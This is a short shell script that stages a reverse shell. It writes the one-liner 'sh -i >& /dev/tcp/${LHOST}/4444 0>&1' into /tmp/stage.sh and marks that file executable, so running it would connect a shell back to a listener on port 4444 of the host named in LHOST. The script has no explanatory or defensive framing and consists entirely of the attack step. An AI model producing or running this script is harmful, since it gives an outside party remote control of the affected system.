#!/bin/sh
echo "sh -i >& /dev/tcp/${LHOST}/4444 0>&1" > /tmp/stage.sh
chmod +x /tmp/stage.sh
